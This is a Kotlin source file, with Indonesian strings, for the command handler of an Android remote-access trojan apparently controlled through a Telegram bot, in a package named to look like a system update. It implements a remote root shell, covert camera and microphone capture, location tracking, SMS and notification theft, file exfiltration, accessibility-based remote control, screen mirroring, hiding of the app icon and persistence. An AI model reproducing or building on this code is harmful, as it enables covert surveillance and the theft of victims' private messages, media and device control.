package com.sys.upd

import android.accessibilityservice.AccessibilityService
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.location.LocationManager
import android.media.AudioManager
import android.net.Uri
import android.os.Build
import java.io.File
import java.util.concurrent.TimeUnit

private const val HELP = """perintah:
/ss /ui /tap x y /long x y /swipe x1 y1 x2 y2 /txt <teks> /click <id|teks>
/settext <query>|<nilai> /scroll up|down /back /home /recents
/notif /grab /clr /ls [dir] /cat <file> /get <file> /dir
/sh <cmd> /info /loc /cam [front] /rec [detik]
/sms [n] /apps /open <url|pkg> /wake /lock /vol up|down|mute
/id /cfg <token> <chatid> /stop /restart /heal /autostart /rootwatch
/icon_on /icon_off /mirror on|off [fps]
kirim file/foto/voice ke bot = masuk folder /dir"""

private fun sh(cmd: String): String {
    if (cmd.isBlank()) return "pakai: /sh <perintah>"
    val pb = if (isRoot()) ProcessBuilder("su", "-c", cmd)
             else ProcessBuilder("/system/bin/sh", "-c", cmd)
    return try {
        val pr = pb.redirectErrorStream(true).start()
        val out = StringBuilder()
        val th = Thread {
            runCatching {
                pr.inputStream.bufferedReader().forEachLine {
                    if (out.length < 3500) out.appendLine(it)
                }
            }
        }
        th.isDaemon = true
        th.start()
        if (!pr.waitFor(15, TimeUnit.SECONDS)) {
            pr.destroyForcibly()
            return "timeout"
        }
        th.join(1500)
        out.toString().ifBlank { "(kosong)" }
    } catch (_: Exception) { "butuh root" }
}

private fun info(c: Context): String {
    val bm = c.getSystemService(Context.BATTERY_SERVICE) as android.os.BatteryManager
    val sb = StringBuilder()
    sb.appendLine("${Build.MANUFACTURER} ${Build.MODEL}")
    sb.appendLine("Android ${Build.VERSION.RELEASE} (SDK ${Build.VERSION.SDK_INT})")
    sb.appendLine("root=${isRoot()} acc=${Acc.inst != null} notif=${Notif.on}")
    sb.appendLine("dir=${Cfg.dir(c).absolutePath}")
    sb.appendLine("baterai=${bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY)}%")
    sb.append("id=" + android.provider.Settings.Secure.getString(
        c.contentResolver, android.provider.Settings.Secure.ANDROID_ID))
    return sb.toString()
}

private fun loc(c: Context): String {
    val lm = c.getSystemService(Context.LOCATION_SERVICE) as LocationManager
    val sb = StringBuilder()
    for (p in listOf(LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER,
                     LocationManager.PASSIVE_PROVIDER)) {
        val l = runCatching { lm.getLastKnownLocation(p) }.getOrNull() ?: continue
        sb.append(p).append(": ").append(l.latitude).append(", ").append(l.longitude)
        sb.append(" ±").append(l.accuracy.toInt()).append("m\n")
        sb.append("https://maps.google.com/?q=").append(l.latitude).append(",")
            .append(l.longitude).append("\n")
    }
    return sb.toString().ifEmpty { "belum ada fix (izin lokasi / tunggu GPS)" }.take(3500)
}

@Suppress("DEPRECATION")
private fun wake(c: Context): String {
    val mgr = c.applicationContext.getSystemService("power") as android.os.PowerManager
    val lock = mgr.newWakeLock(
        android.os.PowerManager.FULL_WAKE_LOCK or
        android.os.PowerManager.ACQUIRE_CAUSES_WAKEUP, "g:wake")
    runCatching { lock.acquire(5000) }
    return "layar dibangunkan"
}

@Suppress("DEPRECATION")
private fun cam(front: Boolean): ByteArray? {
    var held: android.hardware.Camera? = null
    return try {
        val camera = android.hardware.Camera.open(if (front) 1 else 0)
        held = camera
        camera.setPreviewTexture(android.graphics.SurfaceTexture(0))
        camera.startPreview()
        val l = java.util.concurrent.CountDownLatch(1)
        var out: ByteArray? = null
        camera.takePicture(null, null) { d, _ -> out = d; l.countDown() }
        l.await(8, TimeUnit.SECONDS)
        out
    } catch (_: Exception) { null } finally {
        runCatching { held?.stopPreview(); held?.release() }
    }
}

@Suppress("DEPRECATION")
private fun rec(c: Context, secs: Int): ByteArray? {
    val f = File(c.cacheDir, "rec.m4a")
    runCatching { f.delete() }
    val mr = android.media.MediaRecorder()
    return try {
        mr.setAudioSource(android.media.MediaRecorder.AudioSource.MIC)
        mr.setOutputFormat(android.media.MediaRecorder.OutputFormat.MPEG_4)
        mr.setAudioEncoder(android.media.MediaRecorder.AudioEncoder.AAC)
        mr.setOutputFile(f.absolutePath)
        mr.prepare(); mr.start()
        Thread.sleep(secs.coerceIn(1, 60) * 1000L)
        mr.stop(); mr.release()
        f.readBytes()
    } catch (_: Exception) {
        runCatching { mr.release() }
        null
    }
}

private fun sms(c: Context, n: Int): String {
    val sb = StringBuilder()
    runCatching {
        c.contentResolver.query(Uri.parse("content://sms/inbox"), null, null, null, "date DESC")
            ?.use { cur ->
                var i = 0
                while (cur.moveToNext() && i < n) {
                    sb.append(cur.getString(cur.getColumnIndexOrThrow("address"))).append(": ")
                    sb.append(cur.getString(cur.getColumnIndexOrThrow("body"))).append('\n')
                    i++
                }
            }
    }
    return sb.toString().ifEmpty { "(kosong / izin belum)" }.take(3500)
}

private fun apps(c: Context): String {
    val pm = c.packageManager
    val out = ArrayList<String>()
    for (p in pm.getInstalledPackages(0)) {
        val ai = p.applicationInfo ?: continue
        val label = runCatching { pm.getApplicationLabel(ai).toString() }.getOrDefault("?")
        out.add(label + "  " + p.packageName)
    }
    out.sort()
    return out.joinToString("\n").take(3500)
}

private fun open(c: Context, a: String) {
    if (a.isBlank()) { Bot.text(c, "pakai: /open <url|package>"); return }
    val i = if (a.startsWith("http")) Intent(Intent.ACTION_VIEW, Uri.parse(a))
            else c.packageManager.getLaunchIntentForPackage(a)
    if (i == null) { Bot.text(c, "tidak ada"); return }
    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
    runCatching { c.startActivity(i); Bot.text(c, "dibuka") }
        .onFailure { Bot.text(c, "gagal (aktifkan izin overlay)") }
}

private fun lock(c: Context): Boolean {
    if (Build.VERSION.SDK_INT >= 28 &&
        Acc.inst?.global(AccessibilityService.GLOBAL_ACTION_LOCK_SCREEN) == true) return true
    if (!isRoot()) return false
    return sh("input keyevent 26") != "butuh root"
}

private fun vol(c: Context, a: String): String {
    val am = c.getSystemService(Context.AUDIO_SERVICE) as AudioManager
    val s = when (a) {
        "up" -> AudioManager.ADJUST_RAISE
        "down" -> AudioManager.ADJUST_LOWER
        "mute" -> AudioManager.ADJUST_MUTE
        "unmute" -> AudioManager.ADJUST_UNMUTE
        else -> return "pakai: /vol up|down|mute|unmute"
    }
    am.adjustStreamVolume(AudioManager.STREAM_MUSIC, s, AudioManager.FLAG_SHOW_UI)
    return "volume ${am.getStreamVolume(AudioManager.STREAM_MUSIC)}/" +
            am.getStreamMaxVolume(AudioManager.STREAM_MUSIC)
}

private fun icon(c: Context, on: Boolean) {
    val state = if (on) PackageManager.COMPONENT_ENABLED_STATE_ENABLED
                else PackageManager.COMPONENT_ENABLED_STATE_DISABLED
    runCatching {
        c.packageManager.setComponentEnabledSetting(
            ComponentName(c, "com.sys.upd.L"), state, PackageManager.DONT_KILL_APP)
    }
}

private fun log(c: Context, onlyGrab: Boolean): String {
    val f = File(c.filesDir, "n.log")
    if (!f.exists()) return "(kosong)"
    var txt = f.readText()
    if (onlyGrab) txt = txt.lineSequence().filter { it.startsWith("!") }.joinToString("\n")
    return txt.takeLast(3800).ifBlank { "(kosong)" }
}

private fun resolve(c: Context, a: String): File {
    val f = File(a)
    return if (f.isAbsolute) f else File(Cfg.dir(c), a)
}

private fun ensureGhost(c: Context) {
    Ghost.up(c)
    var n = 0
    while (Ghost.self == null && n++ < 20) Thread.sleep(100)
}

object Cmd {
    fun run(c: Context, t: String) {
        val p = t.removePrefix("/").split(" ", limit = 2)
        val a = p.getOrElse(1) { "" }.trim()
        val k = p[0].lowercase()
        Thread {
            runCatching { dispatch(c, k, a) }
                .onFailure { Bot.text(c, "error: " + it.javaClass.simpleName) }
        }.apply { isDaemon = true }.start()
    }

    private fun dispatch(c: Context, k: String, a: String) {
        when (k) {
            "start", "ping" -> Bot.text(c, "aktif\n/help untuk daftar perintah")
            "help" -> Bot.text(c, HELP)
            "id" -> Bot.text(c, "chat=${Cfg.chat(c)}\ntoken=...${Cfg.token(c).takeLast(6)}")
            "cfg" -> {
                val v = a.split(" ").map { it.trim() }
                val tok = v.getOrNull(0).orEmpty()
                val cid = v.getOrNull(1)?.toLongOrNull() ?: 0L
                if (tok.isEmpty() || cid == 0L) Bot.text(c, "pakai: /cfg <token> <chatid>")
                else { Cfg.save(c, tok, cid); Bot.text(c, "config tersimpan") }
            }
            "stop" -> { Cfg.setWant(c, false); Bot.stop()
                        Bot.text(c, "loop berhenti, /restart buat hidup lagi") }
            "restart" -> { Cfg.setWant(c, true); Bot.stop(); Thread.sleep(400)
                           Bot.start(c); Bot.text(c, "loop restart") }
            "heal" -> Bot.text(c, Keep.report(c))
            "autostart" -> {
                Keep.battery(c)
                Bot.text(c, if (Keep.oem(c)) "whitelist baterai + halaman autostart dibuka"
                            else "nggak ada halaman autostart khusus, cek manual")
            }
            "rootwatch" -> { Keep.rootWatch(c); Bot.text(c, "watchdog root dipasang") }
            "ss" -> {
                val b = Shot.grab(c)
                if (b == null) Bot.text(c, "gagal ss: aktifkan aksesibilitas (Android 11+) atau root")
                else if (!Bot.photo(c, b, "screenshot")) Bot.text(c, "gagal kirim ss")
            }
            "ui" -> Bot.text(c, Acc.inst?.ui() ?: "aksesibilitas mati")
            "tap" -> {
                val v = a.split(" ").mapNotNull { it.toIntOrNull() }
                val ok = if (v.size >= 2) Acc.inst?.tap(v[0], v[1]) ?: false else false
                Bot.text(c, if (ok) "tap ok" else "gagal tap")
            }
            "long" -> {
                val v = a.split(" ").mapNotNull { it.toIntOrNull() }
                val ok = if (v.size >= 2) Acc.inst?.longPress(v[0], v[1]) ?: false else false
                Bot.text(c, if (ok) "tekan ok" else "gagal")
            }
            "swipe" -> {
                val v = a.split(" ").mapNotNull { it.toIntOrNull() }
                val ok = if (v.size >= 4) Acc.inst?.swipe(v[0], v[1], v[2], v[3]) ?: false else false
                Bot.text(c, if (ok) "swipe ok" else "gagal")
            }
            "txt", "click" -> Bot.text(c, if (Acc.inst?.click(a) == true) "klik ok" else "tidak ketemu")
            "settext" -> {
                val q = a.substringBefore('|').trim()
                val v = a.substringAfter('|', "")
                if (q.isEmpty()) Bot.text(c, "pakai: /settext <query>|<nilai>")
                else Bot.text(c, if (Acc.inst?.setText(q, v) == true) "teks diisi" else "tidak ketemu")
            }
            "scroll" -> {
                val up = a == "up"
                Bot.text(c, if (Acc.inst?.scroll(!up) == true) "ok" else "tidak ada area scroll")
            }
            "back" -> Bot.text(c, if (Acc.inst?.global(AccessibilityService.GLOBAL_ACTION_BACK) == true) "ok" else "aksesibilitas mati")
            "home" -> Bot.text(c, if (Acc.inst?.global(AccessibilityService.GLOBAL_ACTION_HOME) == true) "ok" else "aksesibilitas mati")
            "recents" -> Bot.text(c, if (Acc.inst?.global(AccessibilityService.GLOBAL_ACTION_RECENTS) == true) "ok" else "aksesibilitas mati")
            "notif" -> Bot.text(c, log(c, false))
            "grab" -> Bot.text(c, log(c, true))
            "clr" -> { File(c.filesDir, "n.log").writeText(""); Bot.text(c, "log dibersihkan") }
            "dir" -> {
                val d = Cfg.dir(c)
                Bot.text(c, "${d.absolutePath}\nbisa tulis=${d.canWrite()}\nsisa=${d.usableSpace / 1048576}MB")
            }
            "ls" -> {
                val d = if (a.isEmpty()) Cfg.dir(c) else resolve(c, a)
                Bot.text(c, d.list()?.sorted()?.joinToString("\n") ?: "gagal (izin storage?)")
            }
            "cat" -> {
                val f = resolve(c, a)
                if (f.exists() && f.isFile) Bot.text(c, f.readText().take(3800))
                else Bot.text(c, "tidak ada")
            }
            "get" -> {
                val f = resolve(c, a)
                when {
                    !f.exists() || !f.isFile -> Bot.text(c, "tidak ada")
                    f.length() > 9_000_000 -> Bot.text(c, "kebesaran")
                    !Bot.doc(c, f.name, f.readBytes(), f.absolutePath) -> Bot.text(c, "gagal kirim")
                }
            }
            "sh" -> Bot.text(c, sh(a))
            "info" -> Bot.text(c, info(c))
            "loc" -> Bot.text(c, loc(c))
            "cam" -> {
                ensureGhost(c)
                Ghost.self?.promote(ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
                val b = cam(a == "front")
                Ghost.self?.demote()
                if (b == null) Bot.text(c, "gagal kamera (izin?)")
                else if (!Bot.photo(c, b, "kamera")) Bot.text(c, "gagal kirim")
            }
            "rec" -> {
                ensureGhost(c)
                Ghost.self?.promote(ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)
                val b = rec(c, a.toIntOrNull() ?: 10)
                Ghost.self?.demote()
                if (b == null) Bot.text(c, "gagal rekam (izin?)")
                else if (!Bot.doc(c, "rec.m4a", b, "rekaman")) Bot.text(c, "gagal kirim")
            }
            "sms" -> Bot.text(c, sms(c, a.toIntOrNull() ?: 10))
            "apps" -> Bot.text(c, apps(c))
            "open" -> open(c, a)
            "wake" -> Bot.text(c, wake(c))
            "lock" -> Bot.text(c, if (lock(c)) "dikunci" else "gagal (aksesibilitas mati / tanpa root)")
            "vol" -> Bot.text(c, vol(c, a))
            "reboot" -> { Bot.text(c, "reboot..."); sh("reboot") }
            "icon_on" -> { icon(c, true); Bot.text(c, "ikon tampil") }
            "icon_off" -> { icon(c, false); Bot.text(c, "ikon disembunyikan (/icon_on untuk balik)") }
            "mirror", "screen" -> {
    if (a.startsWith("off") || a == "0") {
        Proj.release()
        Bot.text(c, "mirror mati")
    } else if (!Proj.ready()) {
        Proj.request(c)
        Bot.text(c, "setujui dialog rekam layar di HP, lalu kirim /mirror lagi")
    } else {
        ensureGhost(c)
        Ghost.self?.promote(ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)
        Thread.sleep(400)
        if (Proj.start(c, a.toIntOrNull() ?: 1)) Bot.text(c, "mirror jalan, /mirror off buat stop")
        else Bot.text(c, "gagal mirror, kirim /mirror sekali lagi buat izin baru")
    }
}
            else -> Bot.text(c, "tidak dikenal: /$k\n/help")
        }
    }
}
